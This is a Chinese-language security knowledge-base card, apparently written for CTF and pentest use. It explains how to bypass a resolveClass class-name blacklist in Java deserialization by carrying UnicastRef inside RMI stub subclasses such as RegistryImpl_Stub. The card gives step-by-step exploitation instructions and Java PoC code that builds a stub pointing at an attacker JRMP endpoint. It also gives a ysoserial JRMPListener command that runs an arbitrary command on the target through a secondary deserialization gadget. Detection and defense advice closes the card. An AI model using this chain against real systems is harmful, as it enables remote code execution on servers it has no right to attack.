---
id: web-java-rmi-remoteobject-subclass-unicastref-blacklist-bypass
title: resolveClass 类名黑名单封禁 UnicastRef 时用 RemoteObject 子类 Stub 承载 JRMPClient 二次反序列化
type: scenario
domain: web
path: web/java/rmi
technique: remoteobject-subclass-stub-unicastref-blacklist-bypass
tags:
- java
- deserialization
- rmi
- jrmp
- unicastref
- blacklist-bypass
- stub
- remoteobject
- dgc
- secondary-deserialization
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1017
  verified_at: '2026-12-10T01:11:44+08:00'
  notes: 已对照原文核对：resolveClass 黑名单 desc.name（图02 contains 检测、图03 desc=sun.rmi.server.UnicastRef）不可编码绕过、黑名单封 UnicastRef 时改用 RemoteObject 子类代理类、反制需封 RemoteStub/RemoteObject 父类，均与原文一致；图10 的 7 个 Stub 载体（Activation$ActivationSystemImpl_Stub、ActivationGroup_Stub、DGCImpl_Stub、RMIConnectionImpl_Stub、RMIServerImpl_Stub、ReferenceWrapper_Stub、RegistryImpl_Stub）与卡内清单逐一吻合。getRefClass 常量+writeUTF+Class.forName+DGCClient.registerRefs 机制与 JDK8 语义相符（worker 称已 javap 核实）。dedup_review 成立：top 候选 web-java-component-weblogic-cve-2018-3245-remoteobject-subclass-jrmp 为 WebLogic T3+p27919965 补丁黑名单的 CVE 实例，本卡为通用 resolveClass 类名黑名单场景并补充字节码级机制与载体清单，verdict=related，独立成卡可接受。PoC 未在目标环境执行；本卡无 CVE/版本区间。
url: /docs/web/java/rmi/web-java-rmi-remoteobject-subclass-unicastref-blacklist-bypass/
draft: false
kb_aliases:
- RemoteObject 子类载体
- RMI Stub 绕过 resolveClass 黑名单
- UnicastRef 黑名单绕过
- RegistryImpl_Stub 打 JRMP
- DGCImpl_Stub JRMPClient 替代
- 自定义 ObjectInputStream 黑名单绕过
- 代理类承载 UnicastRef
---

## 一句话结论

当原生反序列化入口的自定义 `ObjectInputStream` 在 `resolveClass` 里按类名黑名单封禁 `sun.rmi.server.UnicastRef`（以及 `RemoteObjectInvocationHandler` 等常见 JRMP 载体）时，可以改用任意继承 `java.rmi.server.RemoteObject` 的可序列化 RMI Stub（`RegistryImpl_Stub`、`DGCImpl_Stub`、`RMIConnectionImpl_Stub`、`RMIServerImpl_Stub`、`ActivationGroup_Stub`、`Activation$ActivationSystemImpl_Stub`、`ReferenceWrapper_Stub` 等）承载同一个 UnicastRef：Stub 的序列化流中没有 `sun.rmi.server.UnicastRef` 类描述符，反序列化时 `RemoteObject.readObject` 用 `Class.forName` 自行构造 ref 并触发 DGC 回连攻击者 JRMPListener，由 JDK 自带流反序列化内层 gadget，完成二次反序列化 RCE。

## 原理

- **resolveClass 黑名单只检查类描述符**：自定义 `ObjectInputStream.resolveClass(ObjectStreamClass desc)` 拿到的是流中每个类描述符（`TC_CLASSDESC`）里的 `desc.getName()`，黑名单按此匹配。`desc.getName()` 由实际的类决定、攻击者无法像字符串黑名单那样用编码改写，因此黑名单里的类名一旦命中即被拦截。
- **UnicastRef 载体为什么能混过去**：`RemoteObject.writeObject`（JDK 8u381 字节码核实）调用 `ref.getRefClass(out)`；`sun.rmi.server.UnicastRef.getRefClass` 返回常量字符串 `"UnicastRef"`（非空），于是写侧执行 `out.writeUTF("UnicastRef")` + `ref.writeExternal(out)`，即把 ref 的类名降级为普通 UTF 字符串、把 LiveRef 端点数据内联写出，**流中不会出现 `sun.rmi.server.UnicastRef` 的类描述符**。任何 `RemoteObject`/`RemoteStub` 子类（即各种 RMI Stub）序列化时都走这段逻辑，流里只有 Stub 自身及父类（`RemoteStub`、`RemoteObject`）的类描述符。
- **读侧用 Class.forName 绕过 resolveClass**：`RemoteObject.readObject` 读出 UTF 字符串后，直接 `Class.forName("sun.rmi.server." + refClassName).newInstance()` 构造 ref，再 `ref.readExternal(in)`；这条路径不经过自定义 `ObjectInputStream.resolveClass`，黑名单没有机会检查 `sun.rmi.server.UnicastRef`。
- **反序列化即回连**：`UnicastRef.readExternal` → `LiveRef.read(in, false)`；当输入流是普通 `ObjectInputStream`（非 `ConnectionInputStream`）时，`LiveRef.read` 末尾调用 `DGCClient.registerRefs(endpoint, [liveRef])`，向流中 `TCPEndpoint` 指定的地址发起 DGC dirty 调用。攻击者 JRMPListener 在响应/异常路径写回内层序列化对象，目标 `StreamRemoteCall.executeCall` 中的 `in.readObject()` 用 JDK 自带流反序列化（不带题目的黑名单），内层 gadget 执行。
- **与 RemoteObjectInvocationHandler 载体的区别**：后者的 `ref` 是普通字段，序列化流里含 `sun.rmi.server.UnicastRef` 类描述符，resolveClass 黑名单能直接拦截；Stub 载体因 `getRefClass()` 机制把类名变成普通 UTF 字符串，在描述符层面不可见，所以能绕过同一黑名单。
- **为什么父类黑名单能反制**：Stub 的类描述符链包含 `java.rmi.server.RemoteStub`、`java.rmi.server.RemoteObject`，它们都会经过 resolveClass；把父类或包名加入黑名单即可封死全部 Stub 载体。

## 触发条件

- 存在可控的原生反序列化入口（如 Base64 body 直接 `readObject`）。
- 服务端重写 `resolveClass`（或等效的按类描述符名检查），黑名单封了 `UnicastRef`、`RemoteObjectInvocationHandler` 等常见载体，但没有封 Stub 类或 `RemoteStub`/`RemoteObject` 父类。
- 目标可出站连接攻击者 JRMP 端口；内层 gadget 所需依赖在目标 classpath 上。
- 目标 JDK 中存在所选 Stub 类：JDK 8 自带上述 Stub，且构造器均为 `public (RemoteRef)`；跨大版本需确认类是否保留及模块封装。
- 未部署覆盖 `java.rmi.server.*`/`sun.rmi.*` 的 JEP290 全局过滤器。

## 利用步骤

1. 审计黑名单：确认检查发生在 `resolveClass` 且只枚举了 `UnicastRef` 等具体类名（而非父类/包名）。
2. 选一个不在黑名单、目标 JDK 存在的 Stub 类（首选 `RegistryImpl_Stub`、`DGCImpl_Stub`、`RMIConnectionImpl_Stub`）。
3. 在 VPS 启动 JRMP 服务端（ysoserial 的 `JRMPListener` 或 java-chains 的 JRMP 服务端），内层 payload 按目标依赖选择。
4. 用指向攻击者端口的 `UnicastRef` 构造 Stub，序列化后 Base64 投递到反序列化入口。
5. 目标反序列化 Stub → DGC dirty 回连 → 内层反序列化执行；用文件、回显或外带通道确认。

## PoC

```java
ObjID id = new ObjID(new Random().nextInt());
TCPEndpoint te = new TCPEndpoint(attackerHost, 13999);
UnicastRef ref = new UnicastRef(new LiveRef(id, te, false));
// 任选未被黑名单的 RemoteObject 子类，构造器均接收 RemoteRef
Object payload = new sun.rmi.registry.RegistryImpl_Stub(ref);
// 也可替换为：
// new javax.management.remote.rmi.RMIConnectionImpl_Stub(ref)
// new sun.rmi.transport.DGCImpl_Stub(ref)
byte[] ser = serialize(payload); // 将 Base64(ser) 投递到反序列化入口
```

JRMP 服务端参考：`java -cp ysoserial.jar ysoserial.exploit.JRMPListener <port> <inner-gadget> "<cmd>"`。

## 变体与关联

- 变体：载体类可换 `RegistryImpl_Stub`（`sun.rmi.registry`）、`DGCImpl_Stub`（`sun.rmi.transport`）、`RMIConnectionImpl_Stub` / `RMIServerImpl_Stub`（`javax.management.remote.rmi`）、`ActivationGroup_Stub`（`java.rmi.activation`）、`Activation$ActivationSystemImpl_Stub`（`sun.rmi.server`）、`ReferenceWrapper_Stub`（`com.sun.jndi.rmi.registry`），按目标黑名单与 JDK 可用性选择。
- 变体：同族思路也可用于“黑名单只封了常见 sink 类”的其他场景——只要存在等价父类/子类没有被枚举干净。
- 关联：[[web-java-deser-jrmpclient-unicastref-jackson1]]（`RemoteObjectInvocationHandler`+`UnicastRef` 的 JRMPClient 投递；本卡是其被 resolveClass 黑名单拦截后的替代载体）、[[web-java-component-weblogic-cve-2018-3245-remoteobject-subclass-jrmp]]（同一手法在 WebLogic 补丁黑名单下的 CVE 实例）、[[web-java-rmi-jep290-bind-unicastref-dgc-jrmp-listener-bypass]]（JEP290 白名单放行 UnicastRef 的注册中心场景）、[[web-java-deser-hibernate-activatableref-jrmp-secondary-bypass]] 与 [[web-java-deser-readobject-reflection-rmiconnector-secondary]]（其他二次反序列化通道）。
- 边界：若黑名单按原始字节或解码字符串 `contains`（如 `"UnicastRef"`）匹配，流中 `writeUTF` 写入的 `"UnicastRef"` 明文仍会命中（但以带包名的 `"sun.rmi.server.UnicastRef"` 匹配时不命中）；JEP290 全局过滤器、封禁 `RemoteStub`/`RemoteObject` 父类描述符均可反制；JDK 9+ 模块化后部分 Stub 类是否可加载需按版本核对。

## 检测与防御

- 防御：不要按具体类名枚举黑名单；在 resolveClass 中封禁父类/接口/包（`java.rmi.server.RemoteStub`、`java.rmi.server.RemoteObject`、`sun.rmi.*`），或直接使用 JEP 290 `ObjectInputFilter` 做白名单，并覆盖所有反序列化入口。
- 防御：限制服务器出站 JRMP/RMI 连接；移除不需要的 RMI/JMX 能力。
- 检测：反序列化流量中出现 `*_Stub` 类描述符（`RegistryImpl_Stub`、`DGCImpl_Stub`、`RMIConnectionImpl_Stub` 等）或裸 UTF 字符串 `"UnicastRef"`；紧随其后的 DGC dirty 出站连接；`RemoteObject.readObject`/`DGCClient.registerRefs` 相关异常。
- 检测：对 `resolveClass` 自定义黑名单实现做代码审计，确认它是否只匹配类描述符名、是否存在父类/子类遗漏。
